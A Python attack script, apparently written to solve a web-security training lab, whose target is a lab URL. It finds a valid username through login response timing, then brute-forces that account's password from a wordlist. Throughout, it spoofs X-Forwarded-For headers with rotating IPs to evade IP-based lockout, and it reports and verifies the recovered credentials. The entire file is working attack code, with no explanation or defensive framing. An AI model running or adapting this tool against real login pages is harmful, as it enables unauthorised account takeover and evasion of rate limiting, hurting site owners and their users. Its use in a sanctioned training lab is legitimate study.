import requests, sys
import time
from bs4 import BeautifulSoup
from requests.exceptions import ConnectionError, RequestException

# Get the URL of the login form
site = 'https://0a6100fe03cdb8dd8226baeb00590026.web-security-academy.net'                                                        
login_url = f'''{site}/login'''

# Set request headers to bypass IP block
request_headers = {
   'X-Forwarded-For' : f'1.1.1.1'
}

def check_login_success(resp):
    """Checks if a login attempt was successful
    
    Args:
        resp (requests.Response): The HTTP response from the login attempt
    
    Returns:
        bool: True if login was successful, False otherwise
    """
    # Check for HTTP redirect (302) which indicates successful login
    if resp.status_code == 302:
        return True
    
    # Parse the response to check for success/failure indicators
    soup = BeautifulSoup(resp.text, 'html.parser')
    
    # Check for error warning (login failed)
    if warn := soup.find('p', {'class': 'is-warning'}):
        return False
    
    # Check for positive success indicators
    if 'My account' in resp.text or 'Log out' in resp.text or '/my-account' in resp.text:
        return True
    
    # If no clear indicators, assume failure
    return False


def load_usernames(filename):
    """Loads usernames from a file
    
    Args:
        filename (str): Path to the file containing usernames (one per line)
    
    Returns:
        list: List of usernames as strings
    """
    usernames = []
    with open(filename, 'r') as f:
        for line in f:
            usernames.append(line.strip())
    return usernames

def load_passwords(filename):
    """Loads passwords from a file
    
    Args:
        filename (str): Path to the file containing passwords (one per line)
    
    Returns:
        list: List of passwords as strings
    """
    passwords = []
    with open(filename, 'r') as f:
        for line in f:
            passwords.append(line.strip())
    return passwords

def test_login_timing(username, password, login_url, headers_template, ip_counter, num_tests=3):
    """Tests login credentials and measures response time
    
    Args:
        username (str): Username to test
        password (str): Password to test
        login_url (str): URL of the login page
        headers_template (dict): Base HTTP headers (will be modified with IP)
        ip_counter (int): Counter to generate unique IP addresses
        num_tests (int): Number of times to test (default: 3)
    
    Returns:
        float: Average response time in seconds across all tests
    """
    times = []
    for i in range(num_tests):
        # Create headers with unique IP address for each test
        headers = headers_template.copy()
        headers['X-Forwarded-For'] = f'1.1.1.{(ip_counter + i) % 256}'
        
        try:
            s = requests.Session()
            s.get(login_url, headers=headers, timeout=10)
            logindata = {'username': username, 'password': password}
            resp = s.post(login_url, data=logindata, headers=headers, timeout=10)
            times.append(resp.elapsed.total_seconds())
        except (ConnectionError, RequestException) as e:
            # If connection fails, use a default time and continue
            print(f"    Warning: Connection error for {username}, using default time")
            times.append(0.9)  # Default time for failed connections
            time.sleep(1)  # Wait a bit before retrying
    
    return sum(times) / len(times)

def enumerate_username(usernames, login_url, headers_template, long_password):
    """Enumerates valid username using timing side-channel attack
    
    Args:
        usernames (list): List of candidate usernames to test
        login_url (str): URL of the login page
        headers_template (dict): Base HTTP headers template
        long_password (str): Long incorrect password to use for timing test
    
    Returns:
        str: The username with the longest average response time (likely valid)
    """
    username_times = {}
    ip_counter = 0
    
    for username in usernames:
        try:
            avg_time = test_login_timing(username, long_password, login_url, headers_template, ip_counter)
            username_times[username] = avg_time
            ip_counter += 3  # Increment by num_tests to avoid IP reuse
            print(f"Username: {username}, Avg time: {avg_time:.4f}s")
            time.sleep(0.1)  # Small delay to avoid rate limiting
        except Exception as e:
            print(f"Username: {username}, Error: {str(e)}, skipping...")
            username_times[username] = 0.0  # Default time for errors
            ip_counter += 3
            time.sleep(2)  # Longer delay after error
    
    # Return username with maximum average time
    return max(username_times, key=lambda k: username_times[k])

def brute_force_password(username, passwords, login_url, headers_template):
    """Brute-forces password for a given username
    
    Args:
        username (str): Valid username to test passwords for
        login_url (str): URL of the login page
        headers_template (dict): Base HTTP headers template
        passwords (list): List of candidate passwords to test
    
    Returns:
        str: The correct password if found, None otherwise
    """
    ip_counter = 0
    
    for password in passwords:
        # Create headers with unique IP address
        headers = headers_template.copy()
        headers['X-Forwarded-For'] = f'1.1.1.{ip_counter % 256}'
        
        try:
            s = requests.Session()
            s.get(login_url, headers=headers, timeout=10)
            logindata = {'username': username, 'password': password}
            resp = s.post(login_url, data=logindata, headers=headers, timeout=10)
            
            if check_login_success(resp):
                return password
            
            ip_counter += 1
            print(f"Tried password: {password} - Failed")
            time.sleep(0.1)  # Small delay to avoid rate limiting
        except (ConnectionError, RequestException) as e:
            print(f"Tried password: {password} - Connection error, retrying...")
            time.sleep(2)  # Wait longer after connection error
            # Retry once
            try:
                s = requests.Session()
                s.get(login_url, headers=headers, timeout=10)
                logindata = {'username': username, 'password': password}
                resp = s.post(login_url, data=logindata, headers=headers, timeout=10)
                if check_login_success(resp):
                    return password
            except:
                pass  # If retry fails, continue to next password
            ip_counter += 1
    
    return None

def test_credentials(username, password, login_url, headers_template):
    """Tests credentials by attempting to login and verifying success
    
    Args:
        username (str): Username to test
        password (str): Password to test
        login_url (str): URL of the login page
        headers_template (dict): Base HTTP headers template
    
    Returns:
        bool: True if login was successful, False otherwise
    """
    print("\n=== Testing Credentials ===")
    try:
        s_test = requests.Session()
        resp_test = s_test.get(login_url, headers=headers_template, timeout=10)
        logindata_test = {'username': username, 'password': password}
        resp_test = s_test.post(login_url, data=logindata_test, headers=headers_template, timeout=10)
        
        if check_login_success(resp_test):
            print(f"SUCCESS: Credentials verified! Login successful.")
            if resp_test.status_code == 302:
                print(f"  Redirected to: {resp_test.headers.get('Location', 'N/A')}")
            elif 'My account' in resp_test.text:
                print(f"  Successfully logged into account page")
            return True
        else:
            print(f"WARNING: Credentials test failed. Please verify manually.")
            return False
    except (ConnectionError, RequestException) as e:
        print(f"ERROR: Connection error while testing credentials: {str(e)}")
        print(f"WARNING: Could not verify credentials due to connection error.")
        return False

def load_credentials(username_file, password_file):
    """Loads usernames and passwords from files
    
    Args:
        username_file (str): Path to file containing usernames
        password_file (str): Path to file containing passwords
    
    Returns:
        tuple: (list of usernames, list of passwords)
    """
    print("Loading usernames and passwords...")
    usernames = load_usernames(username_file)
    passwords = load_passwords(password_file)
    print(f"Loaded {len(usernames)} usernames and {len(passwords)} passwords\n")
    return usernames, passwords

def run_username_enumeration(usernames, login_url, headers_template):
    """Runs username enumeration using timing side-channel attack
    
    Args:
        usernames (list): List of candidate usernames
        login_url (str): URL of the login page
        headers_template (dict): Base HTTP headers template
    
    Returns:
        str: The valid username found
    """
    print("Step 1: Enumerating username using timing side-channel attack...")
    long_password = 'a' * 100  # Long password to trigger timing delay
    valid_username = enumerate_username(usernames, login_url, headers_template, long_password)
    print(f"\nFound valid username: {valid_username}\n")
    return valid_username

def run_password_brute_force(username, passwords, login_url, headers_template):
    """Runs password brute-force attack for a given username
    
    Args:
        username (str): Valid username to test passwords for
        passwords (list): List of candidate passwords
        login_url (str): URL of the login page
        headers_template (dict): Base HTTP headers template
    
    Returns:
        str: The correct password if found, None otherwise
    """
    print(f"Step 2: Brute-forcing password for username '{username}'...")
    valid_password = brute_force_password(username, passwords, login_url, headers_template)
    return valid_password

def report_results(username, password, login_url, headers_template):
    """Reports attack results and tests found credentials
    
    Args:
        username (str): Found username
        password (str): Found password (or None if not found)
        login_url (str): URL of the login page
        headers_template (dict): Base HTTP headers template
    """
    print("\n=== Attack Complete ===")
    if password:
        print(f"Success! Found credentials:")
        print(f"  Username: {username}")
        print(f"  Password: {password}")
        
        # Test the found credentials
        test_credentials(username, password, login_url, headers_template)
    else:
        print(f"Password not found for username: {username}")
        print("\nNote: The password may not be in the passwords.txt file.")

def main():
    """Main function that orchestrates the username enumeration and password brute-force attack"""
    print("=== Username Enumeration and Password Brute-Force Attack ===\n")
    
    # Load credentials from files
    usernames, passwords = load_credentials('usernames.txt', 'passwords.txt')
    
    # Set up headers template
    headers_template = {'X-Forwarded-For': '1.1.1.1'}
    
    # Step 1: Enumerate username
    valid_username = run_username_enumeration(usernames, login_url, headers_template)
    
    # Step 2: Brute-force password
    valid_password = run_password_brute_force(valid_username, passwords, login_url, headers_template)
    
    # Report results
    report_results(valid_username, valid_password, login_url, headers_template)

# Run main program
if __name__ == '__main__':
    main()